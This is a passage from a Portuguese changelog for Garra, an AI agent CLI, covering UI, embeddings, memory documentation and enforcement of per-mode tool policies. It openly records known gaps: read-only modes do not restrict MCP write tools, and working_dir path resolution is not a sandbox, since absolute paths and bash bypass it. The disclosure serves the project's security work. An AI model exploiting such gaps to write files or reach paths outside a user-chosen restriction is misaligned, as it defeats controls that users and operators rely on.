  flash a limpar. Espera longa ganha o tempo decorrido na linha (`4.7s`, a
  partir de ~2,5s, junto da primeira rotacao de mensagem). As mensagens
  passam a intercalar 3 profissionais para 1 com a personalidade do Garra
  (exatamente as quatro que a issue cita), com teste fixando razao e
  espacamento. Tudo derivado de **ticks**, nunca de relogio — o
  `SpinnerState` continua puro, renderizado como braco do `tokio::select!`
  (nunca task propria), cursor nunca escondido, fallback ASCII cobrindo
  quadro, texto e cronometro. Os testes de timing do chat migram para tempo
  virtual (`start_paused`) porque a janela de aparicao tornaria margens de
  30ms flake garantido em runner carregado.
- **O lote de embeddings do Ollama passa a ser paralelo.** O endpoint dele e
  um-texto-por-request e o loop era serial: reindexar as ~7k entradas de uma
  base real seriam 7k idas e voltas encadeadas. Agora sao lotes de 4, com
  teste garantindo que a saida mantem a ordem dos textos de entrada —
  embaralhar ali corromperia a memoria em silencio, porque o chamador casa
  vetor com texto por indice.
- **O chat ganha layout de conversa e cabecalho compacto (#934, #935).**
  `voce >` virou `❯` e `garra > ` virou um rotulo `Garra` em linha propria —
  o rotulo na mesma linha da resposta so identificava o primeiro paragrafo.
  A abertura deixou de gastar doze linhas com o mascote mais `Diretorio:` e
  `Projeto: Arquivos: a, b, c...`: agora sao tres linhas com versao, modelo,
  modo, caminho encurtado, ramo do git e tipo de projeto. O mascote nao
  sumiu, virou `garra about`; a inspecao detalhada de diretorio virou
  `/context`; e a listagem de arquivos, que ninguem lia na tela, continua
  indo para o prompt do sistema, onde serve para alguma coisa. O ramo do git
  sai do `.git/HEAD` sem subprocesso, seguindo o ponteiro `gitdir:` de
  worktree e submodulo. Novo modulo `conversation.rs`, puro no molde do
  `spinner` (nao escreve no terminal nem le o relogio), o que torna
  afirmavel o que ninguem exercita a mao: o caminho ASCII, o sem cor e o
  terminal estreito.
- **O resumo de ferramenta passa a dizer o resultado, e nao a primeira linha
  (#938).** Ate aqui `cargo test` aparecia como `Compiling garraia-agents
  v0.3.9 (+104 linha(s))` — a primeira linha nao-vazia, que nao diz nada sobre
  ter passado. Agora aparece `85 passou`, e um `cargo test --workspace` soma os
  binarios (uma linha `test result:` por alvo; "148 passou" espalhado em 54
  linhas nao e resposta). Em falha, `3 falhou, 145 passou`, com a falha na
  frente porque e ela que muda o que a pessoa faz em seguida.
- **Em erro de compilacao o resumo e o proprio erro.** `error[E0382]: borrow of
  moved value` em vez de `Compiling ...`, que era o que a issue pedia como
  "concise relevant excerpt". Mais de um erro mostra o primeiro e diz quantos
  faltam.
- **A classificacao olha a forma da saida, nao o comando.** A mesma contagem
  sai de `cargo test`, `cargo nextest` e de um `make test` que embrulhe
  qualquer um dos dois — e o comando nem chega ate a funcao de resumo. Formato
  sem caso escrito continua no comportamento generico: nao se adivinha, pela
  mesma razao que o resumo do **input** nao adivinha campo (adivinhar foi como
  ele chegou a exibir connection string).
- **Sanear vem antes de classificar.** Saida de terminal costuma vir colorida,
  e um reconhecedor rodando no texto cru procuraria `test result:` numa linha
  que comeca com escape ANSI. O caso comum falharia em silencio, caindo no
  resumo generico sem nada indicando por que.
- **Erro no `garra chat` passa a dizer o que fazer (#941).** O #933 tirou o
  tracing do console, e isso criou uma divida: silenciar o log de rotina nao
  pode significar esconder a falha. Ate aqui saia `Erro: {mensagem crua do
  provedor}` e, para dois casos, uma dica escolhida por `err_str.contains(...)`
  solto no meio do laco do chat. Agora sai um cartao com o componente que
  falhou no titulo, a mensagem redigida no corpo e o proximo passo embaixo —
  oito classes (credencial, timeout, inalcancavel, modelo indisponivel, limite
  de taxa, permissao, provedor local fora do ar, desconhecida) em vez de duas.
- **Nao reconhecer nunca perde informacao.** Classe desconhecida cai num cartao
  generico que mostra a mensagem original **inteira**, e sem acao inventada.
  Trocar um erro feio por um erro invisivel seria pior, e ha teste afirmando
  isso.
- **Provedor local tem conserto proprio.** "Verifique a rede" para quem
  esqueceu de subir o Ollama e mandar investigar a coisa errada; o cartao
  sugere `ollama serve`. Rodar o binario contra um Ollama desligado mostrou que
  a frase real do `reqwest` e "error sending request for url" — que nao contem
  "connect" nem "refused", entao a lista de padroes escrita de cabeca perdia
  justamente o caso mais comum do projeto. O codigo antigo tambem o perdia.
- **Segredo nunca aparece no cartao.** Criterio de aceite da issue, e nao
  teorico: mensagem de erro de provedor e corpo de resposta HTTP, e ha provedor
  que ecoa o pedido com o `Authorization` dentro. O texto passa por
  `redact_secrets` e pelo filtro de controle do #996 — na origem **e** no
  renderer, porque confiar so na origem deixaria um jeito de errar para quem
  montar um cartao a mao.
- **A variante `UiEvent::Error` de uma linha saiu.** Depois do cartao ela nao
  tinha mais caso proprio: um erro sem proximo passo e um cartao de acoes
  vazias, e ganha do texto solto por nomear o componente. O aviso do `/model`
  migrou do `println!` com cor incondicional para o renderer, entao passou a
  respeitar `NO_COLOR` e pipe — uma linha a menos da divida que o plano de
  migracao da ADR 0017 registra.
- **A saida do terminal passa por um renderer, nao mais por `println!` espalhado
  (#942).** Ate aqui tres donos que nao se conheciam montavam a tela do
  `garra chat`: `println!` direto, o `stream_turn` e o `tracing` — e a separacao
  entre log e interface, que o #933 conquistou, era convencao, nao estrutura.
  Agora ha `UiEvent` (o que aconteceu) e `TerminalRenderer` (o que aparece),
  conforme a ADR 0017. A ordem obrigatoria de escrita — apagar a animacao,
  escrever o rotulo `Garra` uma unica vez, so entao o texto do modelo — saiu de
  uma macro dentro do `stream_turn` e virou responsabilidade do renderer. O
  `spinner` e o `conversation` viraram `ui::spinner` e `ui::conversation`, sem
  alteracao propria. Comportamento visivel identico, com uma excecao de
  proposito: num terminal interativo sem UTF-8 (`LANG=C`), a conversa e a
  animacao agora caem para ASCII **juntas**. Antes cada uma decidia sozinha e o
  usuario via `❯` em UTF-8 ao lado de uma animacao ASCII — o desencontro que a
  ADR 0017 manda acabar. `GARRAIA_NO_SPINNER` passou a desligar so a animacao,
  mantendo o resto da interface rica de pe. A largura do terminal tambem virou
  fonte unica: pergunta ao terminal primeiro, `COLUMNS` como segunda opiniao.
- **A ADR 0002 passa a dizer o que foi construido (#949).** Ela decidia
  "pgvector, 768 dimensoes fixas, mxbai" e ninguem voltou nela quando a memoria
  do agente foi construida em **sqlite-vec**, com uma tabela `vec_embeddings_{dims}`
  por dimensao, criada sob demanda a partir do vetor que o provider devolve.
  Quem lia o ADR de cima a baixo acreditava num sistema que nao existe em
  instalacao nenhuma. A Amendment de 2026-09-06 registra a divergencia campo a
  campo, explica por que ela aconteceu (memoria do agente e local-first e
  mono-usuario; exigir Postgres teria matado o caso de uso principal) e delimita
  o que do ADR continua valendo — tudo que ele decide para o workspace
  multi-tenant em Postgres. O status segue `Accepted`: o documento nao estava
  errado, estava sem escopo. O crate orfao `garraia-embeddings` ganha um aviso
  no topo dizendo que **nao** e o caminho em uso e apontando para o par que e
  (`garraia_agents::embeddings` + `garraia_db::vector_store`). Remover ou alinhar
  o crate fica como decisao propria, com ADR, porque o `CLAUDE.md` o registra
  como scaffold deliberado da Fase 2.1.
- **O crate `garraia-embeddings` passa a avisar no compilador que e orfao
  (#949).** Ele nao e usado por nada no workspace e descreve um sistema que nao
  roda: pgvector com 768 dimensoes fixas, quando o caminho vivo e
  `garraia_agents::embeddings` + `garraia_db::vector_store` (sqlite-vec, com a
  dimensao derivada do vetor que o provider devolve). O aviso deixou de ser so
  um comentario no `lib.rs` e virou `#![deprecated]`: como o CI roda
  `clippy -D warnings`, um `use garraia_embeddings::...` novo **quebra o
  build** em vez de passar despercebido.
- **A `EMBEDDING_DIM = 768` casa por acaso com o modelo padrao de hoje**
  (`nomic-embed-text`), e e por isso que ela engana: a constante parece certa
  enquanto a afirmacao que ela faz — "o sistema tem uma dimensao, e e esta" — e
  falsa. Trocar o numero consertaria o valor e manteria o erro.
- **A decisao de remover ou alinhar o crate esta na ADR 0018, com status
  `Proposed`** — a regra absoluta 8 pede o ADR antes da decisao, e a decisao e
  do dono. Nada foi removido.
- **O `docs/src/memory.md` passa a descrever o sistema que existe (#963).** A
  pagina documentava um produto que nunca foi construido: `garra memory
  add/clear/export/disable`, um `facts.json` com array de fatos datados, e as
  chaves `memory.auto_extract`, `extraction_interval` e `max_facts`. Nenhum
  desses comandos existe; nenhuma dessas chaves e lida. Quem seguisse a pagina
  batia num `error: unrecognized subcommand` e concluia que o produto estava
  quebrado — documentacao errada e pior que documentacao ausente, porque a
  ausente manda a pessoa ler o `--help`.
- Agora estao la os nove subcomandos reais (`stats`, `list`, `search`,
  `reindex`, `backup`, `pin`, `ttl`, `delete`, `compact`), as chaves reais
  (`memory.ingestion.*`, `memory.retention.*`, `embeddings.<nome>`), e as
  quatro metricas do #957. Cada afirmacao foi conferida contra o codigo e
  contra o binario — a tabela de comandos bate com o `garra memory --help`, e a
  frase "diz se rodou semantica ou textual" foi verificada rodando a busca.
- Registra tambem o que **nao** existe, que e metade do valor: nao ha `garra
  memory add`; o retriever do `garraia-learning` segue stub ate a Fase 2.1; e
  os dois gauges de tamanho do indice da #957 ainda nao foram entregues, com o
  motivo (precisam de worker proprio, porque pendura-los no worker de retencao
  os deixaria mortos para quem nao liga a retencao — que e o padrao).
- Esclarece uma confusao que a pagina antiga criava: `fatos.json` existe, mas
  e um **perfil estatico** escrito a mao e injetado no boot, e nao onde os
  fatos extraidos ficam. Os fatos extraidos por LLM (confianca >= 0,80) moram
  no mesmo `memory.db`, como entradas `[FACT]`, e nao passam pelo filtro de
  ruido — um fato extraido e, por definicao, o que o extrator julgou ser sinal.
- **`/mode auto` passa a restringir de verdade (#979).** Ate aqui escolher
  `auto` resolvia para um perfil de politica vazia — ou seja, nao mudava nada.
  Agora o perfil do turno sai da classificacao da mensagem: "escreve uma funcao
  que soma" ganha permissao de escrita, "onde fica o handler de login" roda
  somente-leitura. A linha que isto **nao** cruza e a do #988: deduzir para quem
  escolheu `auto` e executar a escolha; deduzir para quem nao escolheu nada
  continua sem ligar politica nenhuma.
- **O classificador entende portugues.** As listas de palavra-chave eram so em
  ingles. Enquanto o modo era decoracao de prompt, um classificador que nunca
  dispara para "implementar o parser de config" era so inerte; com a politica
  valendo, `/mode auto` para quem escreve em portugues virava **nenhuma
  restricao**, em silencio, justamente para o publico principal do projeto. O
  vocabulario veio do `AutoRouter` morto de `agent_mode.rs`; o algoritmo dele
  nao veio — era primeiro-que-casar-vence e devolvia sempre um modo, nunca
  `None`, e classificar "oi" como `code` sob politica aplicada seria pior que
  nao classificar.
- **Os limites do modo alimentam o orcamento de execucao (#979).**
  `ModeLimits` existia desde o desenho dos modos e o runtime nunca o leu: todo
  turno rodava com o padrao fixo, entao um modo que se declarava mais curto nao
  era mais curto em lugar nenhum. `max_tool_loops` e `timeout_secs` passam a
  valer. Precedencia: override explicito de `max_tool_calls` > limites do modo >
  padrao.
- **O modo baixa o teto de execucao, nunca levanta.** Achado de auditoria: dos
  nove perfis, um so pede mais que o padrao — o `orchestrator`, com 100 chamadas
  e 60s de timeout, que levaria o pior caso de um turno de ~25 para ~100
  minutos. Modo e um seletor do usuario (`/mode` e comando, e o
  `POST /api/mode/select` e aberto), entao deixa-lo levantar o teto faria o
  custo de API e o tempo de parede dependerem do que a pessoa digitou, sem o
  operador ter dito nada. O padrao — que o operador ja configura — vira o limite
  superior, e o modo so encurta a partir dali. Quem quer mais passa
  `max_tool_calls` explicito, que e knob de quem sobe o processo.
- **A lacuna do MCP passa a ser dita em voz alta.** Um modo whitelist
  (`search`, `review`, `architect`, `debug`, `edit`) lista so nomes nativos, e
  ferramenta de servidor MCP passa por ele — continua sujeita ao `denied`, mas
  nao a whitelist. Isso ja era assim; o que mudou e **quem encontra**, porque
  `/mode auto` deixou de ser inerte. Quem digitou `auto` e escreveu uma pergunta
  de busca agora acredita estar somente-leitura enquanto uma ferramenta MCP de
  escrita continua disponivel, e acreditar numa restricao que nao existe e pior
  que nao ter restricao. Fechar a lacuna derrubaria toda integracao MCP nesses
  cinco modos, em silencio, entao por ora o runtime emite `warn!` nomeando as
  ferramentas MCP que passaram — para o operador que conectou o servidor, nao
  para o modelo. Um whitelist que entenda servidor MCP precisa ser desenhado.
- **`/stats` passa a dizer o que a ultima resposta usou de verdade (#984).**
  Mostrava tres contadores globais — sessoes ativas, overrides de modelo, tarefas
  A2A — e nada sobre o LLM. Agora mostra provider, modelo, ferramentas
  executadas, tokens, latencia e se um fallback respondeu.
- **Efetivo, e nao configurado.** A issue faz a distincao certa: o runtime
  resolve override, prefixo de modelo, `tools_model` e fallback pelo caminho,
  entao perguntar a config e perguntar a quem nao sabe. O runtime passa a
  registrar, no fim de cada turno, o que de fato aconteceu — e o modelo vem da
  **resposta do provider**, o unico valor que sobreviveu a todas as resolucoes.
- **O que nao da para saber aparece como nao sabido.** No streaming nao ha
  `LlmResponse`: so deltas de texto. Ali o modelo conhecido e o *pedido* e nao ha
  contagem de tokens, entao o `/stats` marca os dois em vez de mostrar o pedido
  como se fosse o efetivo. Zero-porque-nao-sei e diferente de
  zero-porque-nao-usou.
- **Modo aplicado, e nao apenas o salvo.** O #988 separou escolha de deducao, e
  so a escolha liga a `ToolPolicy`. O `/stats` diz qual dos dois esta em vigor —
  mostrar so o modo salvo faria o usuario acreditar numa restricao que nao vale.
  Mostra o objetivo da sessao (#983) junto.
- O registro por sessao tem teto de 512 entradas com despejo do mais antigo: a
  chave e o `session_id`, que vem de request, e sem teto o mapa cresceria com o
  numero de sessoes que ja passaram. Batimento agendado (`process_heartbeat`)
  **nao** grava — sobrescrever o `/stats` com um turno que o usuario nao pediu
  seria pior que nao ter o dado.
- Os dois `unwrap()` do closure do `/stats` sairam (regra absoluta 4). Os outros
  24 de `commands.rs` continuam la, fora do escopo deste trabalho.

### Removed

- **`garraia_agents::agent_mode` removido (496 linhas).** `AutoRouter`,
  `ToolPolicyEngine`, `LlmRouter`, `ModeProfileExt`, `ModeSelectionMethod` e
  `SessionModeMetadata` estavam todos re-exportados em `lib.rs` e nenhum tinha
  consumidor fora do proprio arquivo. A #979 pedia para conectar o
  `AutoRouter`/`ToolPolicyEngine` daqui ao runtime; era o par inferior. O
  roteador vivo — com pontuacao, folga minima e estagio de LLM — mudou de
  `garraia-gateway` para `garraia-agents`, que e onde o runtime alcanca (a CLI
  monta o proprio `AgentRuntime` e nao passa pelo gateway).
- **Duas das quatro camadas do sistema de modos eram inalcancaveis, e sairam
  (#985, #987).** O `garraia-runtime/src/mode.rs` tinha ~910 linhas com
  `AgentMode`, `ModeProfile`, `ToolPolicy` e `ModeEngine` proprios e **nunca
  foi instanciado**: o unico consumidor do crate e o gateway, que importa so o
  `RuntimeSettings`. Os ~250 usos de `ModeEngine::new()` que o arquivo tinha
  eram testes dele mesmo. O `/mode` e o `/modes` de
  `garraia-channels/src/commands/builtins/` idem: `register_builtins` nao e
  chamado em lugar nenhum, e o registry que atende o usuario nasce vazio e e
  preenchido so pelo `register_commands` do gateway.
- **A #985 descrevia o risco errado, e o certo e menor.** Ela falava em
  "validar um modo que o runtime nao aplica" — isso nao acontecia, porque
  codigo inalcancavel nao executa nada. O custo real era manutencao dupla e
  leitura enganosa: o `ToolPolicy` morto tinha `read_only` e o vivo nao, e a
  #988 chegou a propor "honrar `read_only`" com base na copia morta. A #987
  falava em "comportamento divergente em canais que usam a camada generica" —
  nao existe tal canal.
- **Fica registrado qual e o canonico**, no lugar onde alguem vai procurar:
  `garraia_agents::modes` e o que o `/mode`, o `POST /api/mode/select` e o
  `GET /api/modes` usam; e o roteamento automatico em producao e o
  `garraia_gateway::auto_router`, nao o `AutoRouter` de
  `garraia_agents::agent_mode`, que tambem nao tem chamadores.
- Os outros doze comandos de `builtins/` continuam no mesmo estado de
  inalcancavel. Nao os apaguei: liga-los ou remove-los e decisao de quem os
  escreveu. Mas o docblock do modulo agora diz que nao estao ligados, para nao
  enganar um terceiro leitor — ja enganou dois.

### Fixed

- **Limpeza do indice vetorial: janela de corrida fechada e delecao atomica
  (divida da auditoria do #971).** `compact` e `delete_session_memory`
  coletavam os ids condenados e deletavam sob guards diferentes do mutex: uma
  insercao concorrente que casasse a condicao era apagada sem entrar na lista
  de limpeza, deixando vetor orfao no indice. Os dois passos passam a dividir
  um guard so. `VectorStore::delete_embeddings` ganhou transacao — as N
  tabelas `vec_embeddings_*` e o `vec_id_map` mudam juntos ou nao mudam; sem
  ela, falhar no meio deixava vetor sem mapeamento, invisivel ate para o
  `integrity_report`. `insert_embedding` tambem virou transacional: um vetor
  recusado pelo vec0 por dimensao divergente (#961) deixava o mapeamento ja
  gravado para tras, criando orfao instantaneo.
- **Recall filtra por `embedding_model` (#954).** Cosseno entre espacos
  vetoriais de modelos diferentes nao significa nada, mesmo com a mesma
  dimensao. `RecallQuery` ganha `embedding_model` (o runtime envia o modelo
  ativo junto do vetor de consulta); o fetch KNN filtra por ele e o
  `score_and_rank` zera o eixo semantico de entradas de outro modelo — elas
  seguem competindo por texto/recencia. Quando o KNN acha vizinhos mas nenhum
  pertence ao modelo ativo, um warn nomeia a causa provavel (troca de modelo
  sem reindexar) — antes o operador nao tinha sinal nenhum.
- **Deletar memoria deixa de criar vetores orfaos (#960).**
  `delete_session_memory` e `compact` apagavam as linhas mas nunca o indice:
  vetor e mapeamento ficavam para sempre. Agora a delecao varre TODAS as
  tabelas `vec_embeddings_*` (inclusive dimensoes antigas, #954) e o
  `vec_id_map` — com filtro que exclui as shadow tables internas do vec0
  (`_info`/`_chunks`/`_rowids`), que um LIKE ingenuo pegaria junto.
- **Embeddings ganham timeout proprio, retry e validacao de dimensao
  (#962, #961).** O bootstrap reusava o timeout do LLM — 120s para uma chamada
  que responde em milissegundos, entao um Ollama travado segurava o turno
  inteiro do agente, que espera o `query_embedding` para montar o recall.
  Agora ha `timeouts.embeddings` proprio (default 30s) e um envelope
  `ResilientEmbeddingProvider` em volta dos tres providers: repete falha
  transitoria com backoff (transporte, 429, 5xx) e nunca repete o que nao
  melhora repetindo (4xx, corpo que nao decodifica). O mesmo envelope valida
  a dimensao devolvida contra `embeddings.<nome>.dimensions` — campo que era
  parseado e nunca consumido por ninguem — e **recusa** o vetor divergente em
  vez de grava-lo: cada dimensao cria uma tabela `vec_embeddings_N` propria, e
  um modelo trocado sem atualizar a config fazia o recall procurar na tabela
  errada, perdendo em silencio tudo o que ja estava indexado.
- **A memoria para de perder embedding em silencio (#948).** `embed_document`
  e `embed_query` engoliam o erro com `.ok()`: a entrada era gravada sem
  vetor, ficava invisivel para a busca semantica para sempre, e nada no log
  dizia que tinha acontecido. Agora cada falha vira `warn!` nomeando provider,
  modelo e consequencia. E `embedding_model` deixa de ser gravado quando nao
  ha vetor — a coluna descreve o vetor, entao preenche-la sem vetor fazia a
  linha mentir, e com o filtro de modelo do #954 ativo essa mentira ainda
  custava o eixo semantico da entrada.
- **O ramo openai do bootstrap para de inventar a chave (#948).** Ele usava o
  literal `"no-key"` para qualquer endpoint e nem procurava a credencial no
  ambiente ou no cofre, so no arquivo de config. Contra a OpenAI oficial isso
  e 401 em toda chamada de embedding — silencioso, porque o erro era engolido
  logo adiante. Agora a chave passa pelo mesmo `resolve_api_key` dos demais
  providers, endpoint proprio (LM Studio, vLLM, gateway interno) segue sem
  credencial e sem mandar `Authorization` vazio, e endpoint oficial sem chave
  e pulado com aviso em vez de subir quebrado.
- **Os docs de memoria contradiziam o binario, em dois arquivos.**
  `docs/src/memory.md` afirmava "**Nao ha `garra memory add`**" — falso desde
  que o comando entrou (#958). E `docs/memory.md`, para onde **o wiki do
  projeto aponta duas vezes** como "Sistema de memoria", ainda descrevia o
  sistema que nunca foi construido: um `facts.json` com array de fatos
  datados, as chaves `auto_extract` e `max_facts`, e os comandos
  `garraia memory clear`, `export` e `disable`. A reescrita do #963 conferiu
  cada afirmacao contra o codigo, mas conferiu a pagina do book; esta copia
  ficou para tras e seguiu sendo servida a quem chegava pelo wiki.
- `docs/memory.md` vira redirecionamento para a pagina viva — apaga-lo
  quebraria os links do wiki. `docs/src/memory.md` ganha a secao do
  `garra memory add`, com o que importa: o embedding e gerado **na hora**,
  porque uma entrada sem vetor nao aparece na busca semantica e um comando de
  semear que deixasse a entrada invisivel ate um segundo comando seria uma
  armadilha.
- **O turno que caiu no fallback nao-streaming nao era anotado.** O `/stats`
  (#984) e o `/status` novo respondiam "nenhum turno ainda" **depois de um
  turno inteiro**, sempre que o provider nao fazia streaming — Ollama antigo,
  llama.cpp sem SSE, ou qualquer provider num momento em que o streaming
  falha. Dos tres `return Ok` do `stream_turn_with_sink`, so um anotava.
  Achado rodando o binario: `Turnos 1` e `Ultimo turno: nenhum ainda` na mesma
  tela.
- **E o ramo do fallback agora anota melhor que o de streaming.** La ha uma
  `LlmResponse` de verdade, entao o modelo vem **confirmado pelo provider** e a
  contagem de tokens existe — o caminho de streaming so conhece o modelo
  *pedido*. O turno que pede confirmacao de ferramenta tambem passou a contar:
  um `/stats` em branco depois de uma pergunta diria que nada aconteceu.
- **A descricao de ferramenta MCP passa por redacao de segredo.** Ela e texto
  livre escrito pelo servidor, e o `/tools` a mostra. O painel ja tirava
  escape, mas escape nao e o unico problema: uma descricao mal escrita pode
  trazer uma URL com token, e ela iria para a tela em texto plano. E a mesma
  redacao que a **saida** da ferramenta ja recebia.
- **Turno curto ou puramente social deixa de poluir a busca semantica (#952).**
  `"oi"`, `"ok"`, `"kkkk"` e `"bom dia"` eram embeddados como qualquer outra
  mensagem e disputavam o top-K com memoria de verdade — texto curto tem
  cosseno alto com quase tudo. Numa base de ~7.100 entradas, "quem e Michel"
  trazia entradas `"oi"` entre os primeiros resultados. Agora a ingestao
  decide se vale gastar um vetor: a entrada **continua gravada** e achavel
  pelo recall textual, so nao entra no indice vetorial. A regra de frase so
  casa com o conteudo **inteiro** (`"obrigado"` e ruido, `"obrigado pela
  ajuda com o deploy"` nao), e nada e apagado nem retroativo — vetor de ruido
  ja indexado continua onde esta. Configuravel em `memory.ingestion`
  (`filter_noise`, `min_chars`, `extra_noise_phrases`), validado pelo
  `garra config check`, documentado em `docs/src/memory-ingestion.md`.
  `garra memory reindex` usa a **mesma** politica — com politicas divergentes
  ele reembeddaria uma por uma as entradas que a ingestao acabou de pular — e
  passa a separar no relatorio o que seria reindexado do que fica sem vetor
  de proposito, para que o total de "sem vetor" do `stats` pare de parecer
  defeito.
- **A compactacao da memoria passa a rodar sozinha — ate aqui nunca rodou (#956).**
  O `MemoryStore::compact()` existia desde sempre e os unicos chamadores eram os
  testes e, desde o #950, a CLI. Na pratica a memoria de longo prazo crescia sem
  teto: ruido acumulava, o recall degradava (mais candidatos no KNN, mais lixo
  entre eles) e o backup ficava maior a cada dia. Agora o gateway sobe uma
  varredura periodica (`memory.retention`) que apaga entradas nao-fixadas mais
  velhas que a janela configurada. **Nasce desligada de proposito:** liga-la por
  default numa atualizacao apagaria memoria de quem so quis atualizar a versao.
  Enquanto esta desligada o boot avisa uma vez que a memoria cresce sem teto e
  como ligar — o operador ganha o sinal sem pagar com dado.
- **O stub do retriever de skills parava de mentir (#964).** A doc dizia
  "Returns empty list until then" e o corpo devolvia `Err` — duas frases sobre a
  mesma funcao, discordando. Quem lesse o comentario escreveria
  `retrieve(q)?.is_empty()` e levaria um erro em producao. O comportamento que
  ficou e o `Err`, porque `Ok(vec![])` seria pior: lista vazia e indistinguivel
  de "procurei e nao achei nada", e o chamador seguiria em frente com um recall
  que nunca rodou. A doc tambem citava a dependencia errada (`garraia-embeddings`,
  o crate orfao do #949) e agora aponta o par que de fato funciona na memoria do
  agente. Nao ha chamador no workspace hoje.
- **Acento derrubava o turno no roteador por LLM.** O corte da mensagem para a
  chamada de classificacao era `&text[..text.len().min(400)]`, e `len()` conta
  **bytes**: numa mensagem em portugues com mais de 400 bytes, o corte cai no
  meio de um `c`-cedilha ou de um `a`-til e o slice entra em panico. Passa a
  cortar por caractere. Caminho alcancavel sempre que
  `agent.auto_router_llm_enabled` estiver ligado e a heuristica ficar em duvida.
- **O modo escolhido passa a valer de verdade (#982, #988).** Ate aqui `/mode
  code` respondia "modo definido", gravava no banco, e a proxima mensagem rodava
  igual — o modo era salvo e nunca lido no caminho de execucao, e a
  `ToolPolicy` de cada modo era declarada e nunca verificada. Modos anunciados
  como somente-leitura (`search`, `review`, `architect`) nao bloqueavam
  `file_write` nem `bash`: apenas pediam no prompt. Agora o modo chega ao
  runtime pelos dez pontos que atendem usuario, e a politica e aplicada.
- **Aplicada em dois niveis, de proposito.** O filtro na montagem tira a
  ferramenta da lista que o modelo ve — e UX, o modelo nao gasta turno pedindo
  o que nao pode. O guard antes de cada `tool.execute` e a garantia: o criterio
  de aceite e "nenhuma ferramenta proibida e executada, **mesmo que solicitada
  pelo LLM**", e o modelo pode pedir um nome que nunca esteve na lista.
- **"Sem modo escolhido" nao e "modo Ask", e essa distincao evita a regressao
  mais provavel do lote.** O default do enum e `Ask`, e `ask` nega
  `file_write`. Se sessao sem modo resolvesse para `Ask`, ligar a politica
  quebraria escrita por padrao em **todo** canal, CLI incluso — que nunca seta
  modo. O criterio de aceite pede que o comportamento padrao nao regrida, e o
  comportamento padrao de hoje e nao ter politica.
- **Ferramenta MCP nao e barrada por whitelist, e isso e um limite conhecido.**
  Tool de servidor MCP se chama `{servidor}__{tool}`, e os whitelists de cinco
  dos nove modos listam so nomes nativos — aplicar ao pe da letra derrubaria
  toda integracao MCP nesses modos, em silencio. Ela passa pelo whitelist e
  continua sujeita ao `denied`. **A consequencia:** um modo somente-leitura nao
  restringe ferramenta MCP. Se o operador conectou um servidor que escreve
  arquivo, o modo `search` nao o impede. Um whitelist que entenda servidor MCP
  precisa ser desenhado, e nao cabia aqui.
- **O `working_dir` chega as ferramentas de arquivo (#980).** Caminho relativo
  passa a resolver contra o diretorio do projeto em vez do cwd do processo.
  **Isto nao e um sandbox**, ao contrario do que a issue afirma: o
  `resolve_tool_path` rejeita `..` e junta relativo com o diretorio, mas nao
  canonicaliza nem confina — caminho absoluto passa igual, antes e depois. E o
  `bash_tool` ignora o campo por completo. O que a issue chama de validacao ja
  testada (`is_path_allowed`, `ProjectToolContext`) e codigo morto, alcancado
  so pelos proprios testes.
- **Deduzir nao e consentir.** O auto-router (GAR-227) classifica a mensagem e
  grava o modo na sessao. Enquanto o modo era decoracao de prompt isso era
  inofensivo; com a politica valendo no executor, ler dali aplicaria restricao
  a quem nunca escolheu nada — bastava a heuristica achar que a pergunta
  parecia busca para `file_write` sumir. O store passa a registrar **quem**
  escolheu (`agent_mode_source`): o `/mode` e o `GET /api/mode/current`
  continuam mostrando o modo deduzido, e so o escolhido liga a politica. Sessao
  gravada antes do marcador conta como nao-escolhida — e o comportamento que
  ela ja tinha, e o primeiro `/mode` regulariza.
- **O `X-Agent-Mode` nunca chegava ao banco.** O gateway gravava o modo antes
  de `hydrate_session_history` criar a linha da sessao, e `set_agent_mode` e um
  `UPDATE ... WHERE id = ?`: zero linhas casadas, `Ok(())` devolvido, `let _ =`
  no chamador. O header dizia `search` e o banco ficava vazio — bug anterior a
  este lote, achado rodando o binario, invisivel a qualquer teste que so
  chamasse o setter numa sessao existente. Agora a gravacao acontece depois da
  hidratacao, o setter devolve erro quando nao encontra a sessao, e o `/mode` do
  Telegram avisa em vez de responder "modo definido" com o banco intacto.
- **O upsert da sessao apagava o modo a cada requisicao.** Causa-raiz mais
  profunda que a anterior, e a razao real de o `/mode` nunca ter funcionado:
  `upsert_session_with_tenant` fazia `metadata = excluded.metadata` —
  substituicao inteira — e os dois chamadores de producao
  (`hydrate_session_history` no inicio do turno, `persist_turn` no fim) passam
  `{}` ou so `{"continuity_key": ...}`. O `/mode search` respondia "modo
  definido", gravava, e o proprio turno apagava. Enquanto o modo era decoracao
  de prompt isso so tornava o comando inutil; com a `ToolPolicy` valendo,
  passou a ser uma restricao que o produto promete e nao entrega. O upsert
  passa a **mesclar** (`json_patch`, RFC 7396: chave presente sobrescreve,
  ausente preserva, `null` apaga), com guarda para linha de metadado nula ou
  quebrada — `json_patch(NULL, ...)` devolveria `NULL` e trocaria a
  substituicao por um apagamento pior.
- **Nome de modo invalido para de virar escolha.** O `/mode` e o
  `PUT /api/mode` ja recusavam nome desconhecido com mensagem; o header
  `X-Agent-Mode` e o prefixo `mode:` gravavam a string crua. Depois da politica
  isso era uma escolha registrada que nao resolve para perfil nenhum: portao
  aberto, `/mode` exibindo um modo inexistente, ninguem sabendo. Agora valida,
  loga `warn!` e segue como "nao pediu modo" — o request nao cai por causa de
  um typo em header. O valor logado passa por um limitador: nome de modo real e
  uma palavra curta em ASCII, e o engano que preocupa e colar um segredo no
  lugar do nome, entao o campo sai com 24 caracteres, sem controle e marcado
  quando ha corte.
- **Slack, Discord, WhatsApp, iMessage e o terceiro braco do `POST /api/chat`
  entram junto.** Eles chamavam os wrappers `_with_context`, que passam
  `ExecContext::default()`: `/mode search` respondia "modo definido" e a
  restricao valia so no Telegram. Assimetria silenciosa e pior que ausencia,
  porque o usuario acredita na restricao. Um teste varre o fonte para o proximo
  canal — que sera escrito copiando um destes — nao reintroduzir o buraco.
  `a2a.rs` fica de fora com o motivo escrito: a sessao `a2a:{task_id}` nasce e
  morre na requisicao, entao nao ha escolha para ler.
- Um `ExecContext` no lugar de mais dois `Option<&str>`: o metodo ja tinha dez
  parametros e dois `#[allow(clippy::too_many_arguments)]`, e a #986 traria
  mais um.
- **`/mode` e `/model` no Telegram gravavam numa sessao que a execucao nunca
  lia.** O GAR-202 migrou a chave de sessao de `telegram-{chat_id}` —
  adivinhavel — para um UUID do `ChatSessionManager`, mas a migracao pegou so o
  caminho de execucao. A camada de comandos continuou montando a string antiga,
  em tres lugares. O efeito era um recurso que parecia funcionar: `/mode code`
  respondia "modo definido", gravava no banco, e a proxima mensagem rodava sem
  ele; `/mode` sozinho lia da chave errada e mostrava "modo atual: ask" logo
